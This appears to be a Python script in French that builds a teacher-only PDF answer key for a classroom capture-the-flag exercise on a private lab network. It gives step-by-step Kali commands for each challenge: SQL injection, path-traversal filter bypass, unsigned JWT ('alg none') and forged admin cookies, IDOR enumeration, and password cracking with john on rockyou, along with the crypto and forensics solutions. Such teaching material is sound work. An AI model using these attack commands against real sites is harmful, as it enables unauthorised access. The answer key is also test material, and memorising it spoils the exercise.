"""Crée data/CORRIGE-KALI.pdf : solutions pas à pas sous Kali, avec les flags de l'installation.

  pip install reportlab
  python corrige.py

À relancer après « installer.py --reinitialiser » : les flags changent, les commandes restent.
"""
import time

from reportlab.lib import colors
from reportlab.lib.enums import TA_LEFT
from reportlab.lib.pagesizes import A4
from reportlab.lib.styles import ParagraphStyle
from reportlab.lib.units import cm
from reportlab.platypus import (KeepTogether, Paragraph, Preformatted, SimpleDocTemplate, Spacer,
                                Table, TableStyle)
from xml.sax.saxutils import escape

import config
from epreuves.catalogue import CATEGORIES, EPREUVES, TOTAL

FLAG_RE = "grep -o 'CTF{[^}]*}'"

# Pour chaque épreuve : (explication, [(titre de variante ou None, commandes)], outil principal).
# Une variante dont le titre contient « non testée » est signalée comme telle.
SOLUTIONS = {
    "bienvenue": ("Le flag est affiché en bas de la page Règles. En ligne de commande, l'API le renvoie "
                  "directement (connexion préalable, voir « Préparation »).",
                  [(None, "curl -s -b cookies.txt $PLAT/api/regles")], "navigateur / curl"),
    "base64": ("Le message est simplement encodé en Base64 : il suffit de le décoder.",
               [(None, "base64 -d message.txt")], "base64"),
    "cesar": ("Chiffrement de César, décalage inconnu. On essaie les 25 décalages et on garde celui qui fait "
              "apparaître « CTF{ ». Le bon est 19 (soit 7 en arrière).",
              [(None, """a=abcdefghijklmnopqrstuvwxyz
for n in $(seq 1 25); do
  s=${a:n}${a:0:n}
  tr "$a${a^^}" "$s${s^^}" < parchemin.txt | grep -q 'CTF{' && {
    echo "décalage $n :"; tr "$a${a^^}" "$s${s^^}" < parchemin.txt; }
done""")], "tr"),
    "coffre": ("La page affiche une empreinte MD5. On la casse avec la liste rockyou, puis on envoie le mot de "
               "passe trouvé (« sunshine1 ») au coffre.",
               [(None, """# rockyou est compressée sur une Kali neuve
sudo gunzip -k /usr/share/wordlists/rockyou.txt.gz
curl -s $EPR/coffre/ | grep -oE '[0-9a-f]{32}' > hash.txt
john --format=raw-md5 --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
john --show --format=raw-md5 hash.txt
curl -s -d mdp=sunshine1 $EPR/coffre/ | """ + FLAG_RE),
                ("Variante avec hashcat (non testée ici, voir la note en fin de document)",
                 "hashcat -m 0 -a 0 hash.txt /usr/share/wordlists/rockyou.txt")], "john"),
    "xor": ("Attaque à texte clair connu : le message commence par « CTF{ ». XOR des 4 premiers octets avec "
            "« CTF{ » donne la clé (NAVI), qui déchiffre tout le fichier.",
            [(None, """python3 -c '
c = bytes.fromhex(open("chiffre.hex").read())
cle = bytes(a ^ b for a, b in zip(c, b"CTF{"))
print("clé :", cle.decode())
print(bytes(b ^ cle[i % 4] for i, b in enumerate(c)).decode())'""")], "python3"),
    "hexa": ("Chaque paire de caractères hexadécimaux est un octet. xxd les reconvertit en texte.",
             [(None, "xxd -r -p hexa.txt; echo"),
              ("Variante en Python", "python3 -c 'print(bytes.fromhex(open(\"hexa.txt\").read()).decode())'")],
             "xxd"),
    "binaire": ("Chaque groupe de 8 bits est le code ASCII d'un caractère.",
                [(None, """python3 -c '
print("".join(chr(int(b, 2)) for b in open("binaire.txt").read().split()))'""")], "python3"),
    "vigenere": ("Chiffre de Vigenère. Le diplomate est Blaise de Vigenère : la clé est VIGENERE. Elle "
                 "n'avance que sur les lettres ; chiffres, accolades et tirets bas restent en clair. "
                 "On peut aussi utiliser dcode.fr.",
                 [(None, """python3 -c '
cle, i, s = "VIGENERE", 0, ""
for c in open("lettre.txt").read():
    if c.isascii() and c.isalpha():
        b = 65 if c.isupper() else 97
        c = chr((ord(c) - b - (ord(cle[i % 8]) - 65)) % 26 + b)
        i += 1
    s += c
print(s)'""")], "python3"),
    "rsa": ("RSA « manuel » avec e = 3 et sans bourrage. Le message est court : m³ reste plus petit que n, "
            "donc le modulo ne joue aucun rôle et m est simplement la racine cubique entière de c.",
            [(None, """python3 -c '
v = dict(l.split(" = ", 1) for l in open("rsa.txt") if " = " in l)
c, bas, haut = int(v["c"]), 0, 1 << 800
while bas < haut:
    m = (bas + haut + 1) // 2
    bas, haut = (m, haut) if m ** 3 <= c else (bas, m - 1)
print(bas.to_bytes((bas.bit_length() + 7) // 8, "big").decode())'"""),
             ("Variante avec gmpy2 (non testée ici ; sudo apt install python3-gmpy2)",
              """python3 -c '
import gmpy2
v = dict(l.split(" = ", 1) for l in open("rsa.txt") if " = " in l)
m, exacte = gmpy2.iroot(int(v["c"]), 3)
print(int(m).to_bytes(64, "big").lstrip(b"\\0").decode())'""")], "python3"),
    "source": ("Le flag est dans un commentaire HTML. Dans Firefox : Ctrl+U.",
               [(None, f"curl -s $EPR/vitrine/ | {FLAG_RE}")], "curl, Ctrl+U"),
    "robots": ("Le fichier robots.txt révèle un dossier caché, qui affiche le flag.",
               [(None, f"curl -s $EPR/robots.txt\ncurl -s $EPR/zone-interdite-7f3/ | {FLAG_RE}")], "curl"),
    "cookie": ("Le rôle est stocké dans un cookie « profil » en Base64, sans signature. On le décode, on "
               "remplace « visiteur » par « admin », on le renvoie. Dans Firefox : F12, Stockage, Cookies.",
               [(None, """# lire et décoder le cookie
curl -s -c - $EPR/cookie/ -o /dev/null | awk '/profil/ {print $7}' | base64 -d; echo
# fabriquer un cookie admin et l'envoyer
P=$(echo -n '{"utilisateur": "invite", "role": "admin"}' | base64 -w0)
curl -s -b "profil=$P" $EPR/cookie/ | """ + FLAG_RE)], "base64, curl"),
    "factures": ("IDOR : rien ne vérifie à qui appartient une facture. On parcourt les numéros 1001 à 1060 ; "
                 "celle du directeur est la 1017.",
                 [(None, """for i in $(seq 1001 1060); do
  curl -s $EPR/factures/$i | grep -o 'CTF{[^}]*}' | sed "s/^/facture $i : /"
done""")], "boucle curl"),
    "sqli": ("Injection SQL : la requête est construite par concaténation. Une apostrophe provoque une erreur "
             "SQL ; « admin' -- » met le contrôle du mot de passe en commentaire.",
             [(None, """# une apostrophe seule : erreur SQL, l'injection est possible
curl -s --data-urlencode "identifiant='" -d mdp=x $EPR/intranet/ | grep -o 'Erreur SQL[^<]*'
# connexion en admin sans mot de passe
curl -s --data-urlencode "identifiant=admin' -- " -d mdp=x $EPR/intranet/ \\
  | """ + FLAG_RE)], "curl"),
    "traversee": ("Le filtre supprime « ../ » une seule fois : « ....// » redevient « ../ » après son passage.",
                  [(None, """# bloqué : le filtre retire "../"
curl -s "$EPR/documents/lire?nom=../prive/flag.txt" | grep -o 'Fichier introuvable[^<]*'
# contournement
curl -s "$EPR/documents/lire?nom=....//prive/flag.txt" | """ + FLAG_RE)], "curl"),
    "entetes": ("La page est vide, mais le serveur ajoute un en-tête HTTP « X-Secret » à sa réponse. "
                "Dans Firefox : F12, onglet Réseau, cliquer sur la requête, En-têtes de la réponse.",
                [(None, "curl -sI $EPR/entetes/ | grep -i x-secret")], "curl -I"),
    "agent": ("La page n'accepte que le navigateur « NavInterne/2.0 ». Or le User-Agent est choisi par le "
              "client : il suffit de l'imiter.",
              [(None, f"curl -s $EPR/agent/ | grep -o 'Accès réservé[^<]*'\n"
                      f"curl -s -A 'NavInterne/2.0' $EPR/agent/ | {FLAG_RE}")], "curl -A"),
    "sauvegarde": ("L'éditeur du webmaster laisse une copie « .bak » (ou « ~ ») de chaque page modifiée. "
                   "Le fichier de sauvegarde n'est pas interprété : on lit le code source, et le commentaire "
                   "qu'il contient.",
                   [(None, f"curl -s $EPR/maintenance/index.html.bak\n"
                           f"curl -s $EPR/maintenance/index.html.bak | {FLAG_RE}"),
                    ("Variante : chercher les sauvegardes avec ffuf (non testée ici)",
                     "ffuf -u $EPR/maintenance/FUZZ -w <(echo index.html) -e .bak,~,.old,.swp")],
                   "curl"),
    "methode": ("Le guichet refuse GET. La méthode OPTIONS demande au serveur la liste des méthodes "
                "acceptées : PUT en fait partie.",
                [(None, f"curl -si -X OPTIONS $EPR/guichet/ | grep -i allow\n"
                        f"curl -s -X PUT $EPR/guichet/ | {FLAG_RE}")], "curl -X"),
    "javascript": ("Le mot de passe est vérifié par le script de la page, donc lisible par tous : il y est "
                   "écrit sous forme de codes de caractères, à l'envers (« client_jamais_fiable »). "
                   "Dans Firefox : Ctrl+U.",
                   [(None, """K=$(curl -s $EPR/verification/ | grep -o 'const k = \\[[^]]*\\]' | cut -d= -f2)
MDP=$(python3 -c "print(''.join(map(chr, $K))[::-1])")
echo "$MDP"
curl -s "$EPR/verification/coffre?mdp=$MDP" | """ + FLAG_RE)], "curl, python3"),
    "boutique": ("Le prix vient d'un champ caché du formulaire, donc du navigateur. Dans Firefox : F12, "
                 "modifier value=\"1000\" en value=\"1\", puis Acheter. En ligne de commande, on envoie "
                 "directement le prix voulu.",
                 [(None, f"curl -s -d article=flag -d prix=1000 $EPR/boutique/ | grep -o 'Solde insuffisant[^<]*'\n"
                         f"curl -s -d article=flag -d prix=1 $EPR/boutique/ | {FLAG_RE}")], "curl"),
    "jeton": ("Le cookie « jeton » est un JWT signé en HS256 (en-tête.contenu.signature, en Base64url). "
              "Le serveur accepte aussi l'algorithme « none », qui n'a pas de signature : on fabrique un "
              "jeton avec le rôle admin et une signature vide (le point final reste).",
              [(None, """b64u() { base64 -w0 | tr '+/' '-_' | tr -d '='; }
# lire le jeton reçu
curl -s -c - $EPR/jeton/ -o /dev/null | awk '/jeton/ {print $7}'
H=$(echo -n '{"alg":"none","typ":"JWT"}' | b64u)
P=$(echo -n '{"utilisateur":"invite","role":"admin"}' | b64u)
curl -s -b "jeton=$H.$P." $EPR/jeton/ | """ + FLAG_RE)], "base64, curl"),
    "metadonnees": ("Le flag est dans le champ « Comment » des métadonnées PNG.",
                    [(None, "strings photo.png | grep -A1 Comment\ngrep -ao 'CTF{[^}]*}' photo.png"),
                     ("Variante avec exiftool (non testée ici ; sudo apt install libimage-exiftool-perl)",
                      "exiftool photo.png | grep -i comment")], "strings"),
    "poupee": ("Une archive ZIP est collée après la fin de l'image. unzip la lit malgré les octets en trop "
               "(il affiche un avertissement).",
               [(None, "unzip -o affiche.png\ncat secret/flag.txt"),
                ("Variante avec binwalk (non testée ici ; sudo apt install binwalk)",
                 "binwalk affiche.png\nbinwalk -e affiche.png")], "unzip"),
    "journal": ("L'attaquant (203.0.113.66) a fait sortir les données par morceaux vers /collecte. On trie les "
                "morceaux selon n, on concatène les valeurs d, on décode l'URL puis le Base64.",
                [(None, """grep /collecte acces.log | head -3
grep -o 'n=[0-9]*&d=[^ ]*' acces.log | sort -t= -k2 -n | cut -d= -f3- \\
  | python3 -c 'import sys, urllib.parse
print(urllib.parse.unquote("".join(sys.stdin.read().split())))' \\
  | base64 -d; echo""")], "grep, sort, base64"),
    "botte": ("Le fichier est rempli d'octets aléatoires, mais le flag y est écrit en clair : strings "
              "extrait les suites de caractères lisibles.",
              [(None, f"strings botte.bin | {FLAG_RE}")], "strings"),
    "historique": ("Une commande curl envoie un en-tête « Authorization: Basic ». Sa valeur est seulement "
                   "« identifiant:mot_de_passe » encodé en Base64.",
                   [(None, "grep Authorization bash_history.txt\n"
                           "grep -o 'Basic [^\"]*' bash_history.txt | cut -d' ' -f2 | base64 -d; echo")],
                   "grep, base64"),
    "archive": ("Archive ZIP chiffrée (ZipCrypto). zip2john extrait une empreinte que john casse avec la "
                "liste rockyou : le mot de passe est « dragon ».",
                [(None, """zip2john archive.zip > zip.hash
john --wordlist=/usr/share/wordlists/rockyou.txt zip.hash
john --show zip.hash
unzip -P dragon -o archive.zip && cat flag.txt"""),
                 ("Variante avec fcrackzip (non testée ici ; sudo apt install fcrackzip)",
                  "fcrackzip -u -D -p /usr/share/wordlists/rockyou.txt archive.zip")], "zip2john, john"),
    "steganographie": ("Le flag est caché dans le bit de poids faible de la composante rouge, pixel après "
                       "pixel, ligne par ligne, 8 bits par caractère, terminé par un octet nul. L'image "
                       "n'utilise aucun filtre PNG : on lit les pixels directement après décompression.",
                       [(None, """python3 -c '
import struct, zlib
d = open("paysage.png", "rb").read()
w = struct.unpack(">I", d[16:20])[0]
idat, p = b"", 8
while p < len(d):
    n, t = struct.unpack(">I4s", d[p:p + 8])
    if t == b"IDAT": idat += d[p + 8:p + 8 + n]
    p += 12 + n
brut, L = zlib.decompress(idat), 1 + 3 * w
bits = "".join(str(brut[y * L + 1 + 3 * x] & 1)
               for y in range(len(brut) // L) for x in range(w))
octets = bytes(int(bits[i:i + 8], 2) for i in range(0, len(bits) - 7, 8))
print(octets.split(b"\\0")[0].decode())'"""),
                        ("Variante avec zsteg (non testée ici ; sudo gem install zsteg)",
                         "zsteg paysage.png | grep CTF")], "python3"),
    "reseau": ("FTP envoie l'identifiant et le mot de passe en clair. Dans Wireshark : filtre « ftp », ou clic "
               "droit, Suivre, Flux TCP.",
               [(None, "strings capture.pcap | grep -E '^(USER|PASS) '"),
                ("Variante avec tshark (non testée ici ; sudo apt install tshark)",
                 "tshark -r capture.pcap -Y ftp.request -T fields -e ftp.request.command -e ftp.request.arg")],
               "strings / Wireshark"),
    "formulaire": ("Le formulaire de connexion est envoyé en HTTP, donc en clair. Dans Wireshark : filtre "
                   "« http.request.method == \"POST\" », puis Suivre, Flux HTTP. Le mot de passe est encodé "
                   "pour l'URL (%7B = « { », %7D = « } »).",
                   [(None, """strings connexion.pcap | grep -o 'mdp=[%A-Za-z0-9_.-]*' \\
  | python3 -c 'import sys, urllib.parse
print(urllib.parse.unquote(sys.stdin.read().strip()[4:]))'"""),
                    ("Variante avec tshark (non testée ici)",
                     "tshark -r connexion.pcap -Y 'http.request.method == \"POST\"' -T fields -e urlencoded-form.value")],
                   "strings / Wireshark"),
    "dns": ("Le logiciel espion met le secret, en hexadécimal, dans le premier label de requêtes DNS vers "
            "pirate-cdn.example. Dans Wireshark : filtre « dns.qry.name contains \"pirate\" ». On colle les "
            "labels dans l'ordre, puis on décode l'hexadécimal.",
            [(None, """python3 -c '
import re
d = open("dns.pcap", "rb").read()
labels = re.finditer(rb"([\\x01-\\x10])([0-9a-f]+)\\npirate-cdn", d)
h = b"".join(m[2] for m in labels if m[1][0] == len(m[2]))
print(bytes.fromhex(h.decode()).decode())'"""),
             ("Variante avec tshark (non testée ici)",
              "tshark -r dns.pcap -Y 'dns.qry.name contains \"pirate\"' -T fields -e dns.qry.name \\\n"
              "  | cut -d. -f1 | tr -d '\\n' | xxd -r -p; echo")], "python3 / Wireshark"),
    "inverse": ("Le programme retourne le texte, puis fait un XOR de chaque caractère avec (i*7+13). Le XOR "
                "étant sa propre inverse, on refait le XOR sur ATTENDU, puis on retourne le résultat.",
                [(None, """cat verificateur.py
python3 -c '
from verificateur import ATTENDU
print("".join(chr(v ^ ((i * 7 + 13) & 0xFF)) for i, v in enumerate(ATTENDU))[::-1])'""")], "python3"),
    "obfusque": ("Le vrai code est compressé (zlib) puis encodé (Base64), et exécuté par exec. On retire les "
                 "deux couches sans rien exécuter : chaque nombre de SECRET, moins 3, est un caractère.",
                 [(None, """python3 -c '
import base64, re, zlib
src = open("embrouille.py").read()
code = zlib.decompress(base64.b64decode(re.search(r"b64decode\\(\\"([^\\"]+)", src)[1])).decode()
print(code)
print("".join(chr(n - 3) for n in eval(re.search(r"SECRET = (\\[[^]]*\\])", code)[1])))'""")],
                 "python3"),
    "assembleur": ("Chaque bloc charge une valeur dans al, lui applique un XOR, puis écrit l'octet obtenu à "
                   "l'adresse rdi+n. Les blocs sont mélangés : on calcule valeur XOR clé, puis on trie par n.",
                   [(None, """python3 -c '
import re
asm = open("programme.asm").read()
blocs = re.findall(r"mov al, 0x(\\w+)\\s+xor al, 0x(\\w+)\\s+mov byte \\[rdi\\+(\\d+)\\]", asm)
blocs.sort(key=lambda b: int(b[2]))
print("".join(chr(int(a, 16) ^ int(k, 16)) for a, k, _ in blocs))'""")],
                   "python3"),
    "calcul": ("Le calcul change à chaque visite et il faut répondre en moins de 2 secondes, avec le même "
               "cookie de session que la question. Un petit script Python le fait.",
               [(None, """python3 - <<'EOF'
import re, requests
url = "http://10.66.0.1:8001/calcul/"
s = requests.Session()                      # garde le cookie entre les deux requêtes
calcul = re.search(r'id="calcul">([^<]+)<', s.get(url).text)[1]
print(calcul)
r = s.get(url, params={"r": eval(calcul)})  # eval : uniquement des chiffres, * et +
print(re.search(r"CTF\\{[^}]*\\}", r.text)[0])
EOF""")], "python3 requests"),
}

FICHIERS = [e["slug"] for e in EPREUVES if "fichier" in e]


def styles():
    s = {
        "titre": ParagraphStyle("titre", fontName="Helvetica-Bold", fontSize=22, leading=27, spaceAfter=8,
                                textColor=colors.HexColor("#0a2a5e")),
        "categorie": ParagraphStyle("categorie", fontName="Helvetica-Bold", fontSize=16, leading=20,
                                    spaceBefore=14, spaceAfter=6, textColor=colors.HexColor("#0a2a5e")),
        "epreuve": ParagraphStyle("epreuve", fontName="Helvetica-Bold", fontSize=12.5, leading=16,
                                  spaceBefore=10, spaceAfter=1),
        "meta": ParagraphStyle("meta", fontName="Helvetica", fontSize=9, leading=12, spaceAfter=4,
                               textColor=colors.HexColor("#4a5a78")),
        "texte": ParagraphStyle("texte", fontName="Helvetica", fontSize=10, leading=14, spaceAfter=5,
                                alignment=TA_LEFT),
        "variante": ParagraphStyle("variante", fontName="Helvetica-Oblique", fontSize=9, leading=12,
                                   spaceBefore=2, spaceAfter=2, textColor=colors.HexColor("#4a5a78")),
        "code": ParagraphStyle("code", fontName="Courier", fontSize=8.2, leading=10.4, backColor=colors.HexColor("#eef2f7"),
                               borderColor=colors.HexColor("#c9d4e3"), borderWidth=0.5, borderPadding=5,
                               leftIndent=5, rightIndent=5, spaceBefore=4, spaceAfter=8),
        "flag": ParagraphStyle("flag", fontName="Helvetica-Bold", fontSize=10, leading=14, spaceAfter=6,
                               textColor=colors.HexColor("#0b6b3a")),
        "puce": ParagraphStyle("puce", fontName="Helvetica", fontSize=9.5, leading=13, leftIndent=12,
                               bulletIndent=2, spaceAfter=4),
    }
    return s


def code(texte, st):
    return Preformatted(texte, st["code"], maxLineLength=96, newLineChars="")


def entete(canvas, doc):
    canvas.saveState()
    canvas.setFont("Helvetica", 8)
    canvas.setFillColor(colors.HexColor("#4a5a78"))
    canvas.drawString(2 * cm, A4[1] - 1.2 * cm, "Corrigé Kali du CTF · réservé au professeur")
    canvas.drawRightString(A4[0] - 2 * cm, A4[1] - 1.2 * cm, f"Page {doc.page}")
    canvas.restoreState()


def preparation(st):
    p = lambda t: Paragraph(t, st["texte"])
    h = lambda t: Paragraph(t, st["epreuve"])
    fichiers = " ".join(FICHIERS)
    return [
        Paragraph("Préparation", st["categorie"]),
        h("1. Se connecter au VPN"),
        code("""sudo apt install -y wireguard
sudo install -m 600 ctf-joueur001.conf /etc/wireguard/
sudo wg-quick up ctf-joueur001
sudo wg show                     # "latest handshake" doit apparaître""", st),
        h("2. Définir les adresses et vérifier les ports"),
        p("Toutes les commandes de ce document utilisent ces deux variables :"),
        code("""PLAT=http://10.66.0.1:8000      # plateforme
EPR=http://10.66.0.1:8001       # serveur d'épreuves
nmap -sT -p 8000,8001 10.66.0.1""", st),
        h("3. Se connecter à la plateforme en ligne de commande"),
        p("Facultatif : tout peut se faire dans Firefox. Ces deux fonctions servent à télécharger les fichiers "
          "et à envoyer les flags depuis le terminal. Créez d'abord le compte dans le navigateur."),
        code("""mkdir -p ~/ctf && cd ~/ctf        # tout se passe dans ce dossier
csrf() { curl -s -b cookies.txt -c cookies.txt $PLAT/api/session \\
  | python3 -c 'import sys, json; print(json.load(sys.stdin)["csrf"])'; }
api() { curl -s -b cookies.txt -c cookies.txt -H "X-CSRF-Token: $(csrf)" \\
  -H 'Content-Type: application/json' -d "$2" "$PLAT/api/$1"; echo; }
api connexion '{"pseudo":"MON_PSEUDO","mdp":"MON_MOT_DE_PASSE"}'""", st),
        h("4. Télécharger les fichiers des épreuves"),
        code(f"""for s in {fichiers}; do
  curl -s -b cookies.txt -OJ $PLAT/api/epreuves/$s/fichier
done
ls""".replace(f"for s in {fichiers}; do", "for s in " + _couper(fichiers) + "; do"), st),
        h("5. Envoyer un flag"),
        code("""api epreuves/base64 '{"flag":"CTF{...}"}'
# {"message":"Flag exact : 50 points gagnés."}""", st),
        p("Le nom à mettre après <font face='Courier'>epreuves/</font> est l'identifiant de l'épreuve, indiqué "
          "à côté de chaque titre ci-dessous."),
    ]


def _couper(mots, largeur=70):
    lignes, ligne = [], ""
    for m in mots.split():
        if len(ligne) + len(m) + 1 > largeur:
            lignes.append(ligne)
            ligne = ""
        ligne = f"{ligne} {m}".strip()
    return " \\\n         ".join(lignes + [ligne])


def epreuve(e, flag, st):
    explication, blocs, _ = SOLUTIONS[e["slug"]]
    morceaux = [Paragraph(escape(e["titre"]), st["epreuve"]),
                Paragraph(f"{e['points']} points · identifiant : <font face='Courier'>{e['slug']}</font>", st["meta"]),
                Paragraph(escape(explication), st["texte"])]
    for titre, commandes in blocs:
        if titre:
            morceaux.append(Paragraph(escape(titre), st["variante"]))
        morceaux.append(code(commandes, st))
    morceaux.append(Paragraph(f"Flag : <font face='Courier-Bold'>{escape(flag)}</font>", st["flag"]))
    return [KeepTogether(morceaux)]


def recapitulatif(flags, st):
    cellule = ParagraphStyle("cellule", fontName="Helvetica", fontSize=7.6, leading=9.5)
    mono = ParagraphStyle("mono", parent=cellule, fontName="Courier")
    lignes = [["Épreuve", "Pts", "Outil principal", "Flag"]]
    for e in EPREUVES:
        lignes.append([Paragraph(escape(e["titre"]), cellule), str(e["points"]),
                       Paragraph(escape(SOLUTIONS[e["slug"]][2]), cellule),
                       Paragraph(escape(flags[e["slug"]]), mono)])
    t = Table(lignes, colWidths=[4.4 * cm, 1 * cm, 3.4 * cm, 8.2 * cm], repeatRows=1)
    t.setStyle(TableStyle([
        ("FONT", (0, 0), (-1, 0), "Helvetica-Bold", 8),
        ("BACKGROUND", (0, 0), (-1, 0), colors.HexColor("#0a2a5e")),
        ("TEXTCOLOR", (0, 0), (-1, 0), colors.white),
        ("FONT", (1, 1), (1, -1), "Helvetica", 7.6),
        ("ALIGN", (1, 0), (1, -1), "RIGHT"),
        ("ROWBACKGROUNDS", (0, 1), (-1, -1), [colors.white, colors.HexColor("#eef2f7")]),
        ("GRID", (0, 0), (-1, -1), 0.3, colors.HexColor("#c9d4e3")),
        ("VALIGN", (0, 0), (-1, -1), "MIDDLE"),
        ("TOPPADDING", (0, 0), (-1, -1), 2.5), ("BOTTOMPADDING", (0, 0), (-1, -1), 2.5),
    ]))
    return t


def notes(st):
    puce = lambda t: Paragraph(t, st["puce"], bulletText="•")
    return [
        Paragraph("Notes", st["categorie"]),
        puce("Les commandes principales des 16 premières épreuves ont été vérifiées sous Kali Linux, contre une "
             "copie de test de la plateforme. Celles des 20 épreuves ajoutées ont été vérifiées contre le "
             "serveur du CTF (sauf john, zip2john et Wireshark, absents de la machine de test) ; le "
             "mot de passe « dragon » figure bien dans rockyou."),
        puce("Les variantes marquées « non testée ici » (hashcat, exiftool, binwalk, tshark, gmpy2, ffuf, "
             "fcrackzip, zsteg) n'ont pas pu être essayées sur la machine de test. Elles sont classiques, "
             "mais vérifiez-les avant de les montrer en classe."),
        puce("« Calcul éclair » utilise le module Python requests, installé sur Kali. L'adresse "
             "http://10.66.0.1:8001 y est écrite en dur : adaptez-la si besoin."),
        puce("Une fois le CTF arrêté (chrono à zéro ou bouton « Terminer le CTF »), l'envoi d'un flag répond : "
             "« Le CTF est terminé : les flags ne sont plus acceptés. » Pour une démonstration en classe après "
             "le CTF, connectez-vous avec le compte professeur : il peut toujours envoyer des flags, sans "
             "apparaître au classement."),
        puce("Les flags complets restent aussi dans data/SOLUTIONS.md. Pour refaire ce document après "
             "« installer.py --reinitialiser » : python corrige.py (nécessite pip install reportlab)."),
    ]


def creer(sortie=None):
    flags = config.charger_flags()
    manquants = [e["slug"] for e in EPREUVES if e["slug"] not in flags or e["slug"] not in SOLUTIONS]
    if manquants:
        raise SystemExit(f"Épreuves sans flag ou sans solution : {', '.join(manquants)}. "
                         "Lancez d'abord le serveur (ou python installer.py).")
    sortie = sortie or config.DATA / "CORRIGE-KALI.pdf"
    st = styles()
    contenu = [
        Paragraph("Corrigé Kali du CTF", st["titre"]),
        Paragraph(f"{len(EPREUVES)} épreuves, {TOTAL} points. Flags de l'installation en cours, au "
                  f"{time.strftime('%d/%m/%Y')}.", st["texte"]),
        Paragraph("Document réservé au professeur : il contient toutes les solutions et les flags. Après "
                  "« installer.py --reinitialiser », les flags changent, mais les commandes restent valables.",
                  st["texte"]),
        Spacer(1, 4),
        *preparation(st),
    ]
    for categorie in CATEGORIES:
        contenu.append(Paragraph(escape(categorie), st["categorie"]))
        for e in EPREUVES:
            if e["categorie"] == categorie:
                contenu += epreuve(e, flags[e["slug"]], st)
    contenu += [Paragraph("Récapitulatif des flags", st["categorie"]), recapitulatif(flags, st), *notes(st)]
    doc = SimpleDocTemplate(str(sortie), pagesize=A4, title="Corrigé Kali du CTF", author="Professeur",
                            leftMargin=2 * cm, rightMargin=2 * cm, topMargin=1.8 * cm, bottomMargin=1.6 * cm)
    doc.build(contenu, onFirstPage=entete, onLaterPages=entete)
    return sortie


if __name__ == "__main__":
    print(f"Corrigé créé : {creer()}")
